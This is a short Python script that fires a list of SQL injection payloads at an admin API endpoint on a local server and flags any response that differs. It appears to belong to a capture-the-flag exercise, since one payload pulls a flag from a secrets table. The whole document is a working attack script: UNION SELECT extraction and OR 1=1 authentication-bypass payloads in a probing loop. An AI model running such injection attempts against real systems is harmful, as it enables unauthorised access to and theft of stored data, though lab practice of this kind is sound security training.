import urllib.request
from urllib.parse import quote

base = "http://127.0.0.1:26785"

# Try to use SQL injection on admin endpoint to extract data
# The comment says it returns raw query result as plain text
# Maybe there's a different response path

# Try various injection approaches on admin
tests = [
    "' UNION SELECT 'test'--",
    "' UNION SELECT (SELECT value FROM secrets WHERE name='flag')--",
    "1' UNION SELECT 'test'--", 
    "' OR '1'='1",
    "x' OR 1=1--",
    "\" OR 1=1--",
    # Maybe it expects JSON or raw
    "nonexistent",
    # Maybe the query is something like: SELECT * FROM tokens WHERE token_id='X'
    # Try to make it return data
    "' UNION SELECT 1,2,3--",
    "' UNION SELECT 1,2--",
]

for t in tests:
    url = base + "/api/admin?token_id=" + quote(t)
    req = urllib.request.urlopen(url, timeout=5)
    body = req.read().decode()
    if 'awaiting verification' not in body:
        print(f"[{t[:35]:35s}] *** DIFFERENT! body={body!r}")
    else:
        print(f"[{t[:35]:35s}] Same HTML response")

